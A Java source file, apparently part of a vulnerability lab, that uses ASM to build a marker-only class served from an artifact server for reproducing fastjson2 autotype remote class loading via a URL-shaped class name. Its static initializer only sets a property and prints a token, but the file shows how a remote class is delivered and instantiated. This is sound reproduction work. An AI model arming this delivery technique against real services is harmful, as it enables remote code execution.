import org.objectweb.asm.*;

/**
 * Generates the MARKER-ONLY class served by the artifact server.
 *
 * The class's internal name is set to the URL-shaped binary name
 * (jar:http://artifact:8000/probe!/POC) so that defineClass succeeds on JDK 8 when a
 * Boot-style URL classloader resolves the crafted @type. Its static initializer is the
 * observable effect.
 *
 * SAFETY: the static initializer CANNOT run commands. It only
 *   1. sets a fixed JVM system property, and
 *   2. prints a fixed token.
 * There is no Runtime, ProcessBuilder, file write, or network access in the generated
 * bytecode. scripts/static-safety-check.sh enforces this.
 */
public final class Gen {
    static final String MARKER_PROP = "FASTJSON2_LAB_MARKER";
    static final String TOKEN = "FASTJSON2_AUTOTYPE_REMOTE_CLASS_DEFINED";

    public static void main(String[] args) throws Exception {
        if (args.length < 2) {
            System.out.println("usage: Gen <internal-class-name> <output.class> [super-internal-name]");
            return;
        }
        String internalName = args[0];
        String out = args[1];
        // The attacker authors the remote class, so it can extend the victim application's
        // declared polymorphic base. That is what turns "fetched + defined" into "instantiated".
        String superName = args.length > 2 ? args[2] : "java/lang/Object";

        ClassWriter cw = new ClassWriter(ClassWriter.COMPUTE_MAXS);
        cw.visit(Opcodes.V1_8, Opcodes.ACC_PUBLIC | Opcodes.ACC_SUPER,
                internalName, null, superName, null);

        // fastjson2 does not need @JSONType (unlike the 1.x probe path), but keeping the
        // class a well-formed bean makes the reproduction faithful to a real payload.
        MethodVisitor c = cw.visitMethod(Opcodes.ACC_PUBLIC, "<init>", "()V", null, null);
        c.visitCode();
        c.visitVarInsn(Opcodes.ALOAD, 0);
        c.visitMethodInsn(Opcodes.INVOKESPECIAL, superName, "<init>", "()V", false);
        c.visitInsn(Opcodes.RETURN);
        c.visitMaxs(1, 1);
        c.visitEnd();

        // static { System.setProperty(MARKER_PROP, TOKEN); System.out.println(TOKEN); }
        MethodVisitor m = cw.visitMethod(Opcodes.ACC_STATIC, "<clinit>", "()V", null, null);
        m.visitCode();
        m.visitLdcInsn(MARKER_PROP);
        m.visitLdcInsn(TOKEN);
        m.visitMethodInsn(Opcodes.INVOKESTATIC, "java/lang/System", "setProperty",
                "(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;", false);
        m.visitInsn(Opcodes.POP);
        m.visitFieldInsn(Opcodes.GETSTATIC, "java/lang/System", "out", "Ljava/io/PrintStream;");
        m.visitLdcInsn(TOKEN);
        m.visitMethodInsn(Opcodes.INVOKEVIRTUAL, "java/io/PrintStream", "println",
                "(Ljava/lang/String;)V", false);
        m.visitInsn(Opcodes.RETURN);
        m.visitMaxs(0, 0);
        m.visitEnd();

        cw.visitEnd();
        java.nio.file.Files.write(java.nio.file.Paths.get(out), cw.toByteArray());
        System.out.println("[gen] wrote " + out + " internalName=" + internalName + " extends " + superName + " (marker-only)");
    }
}
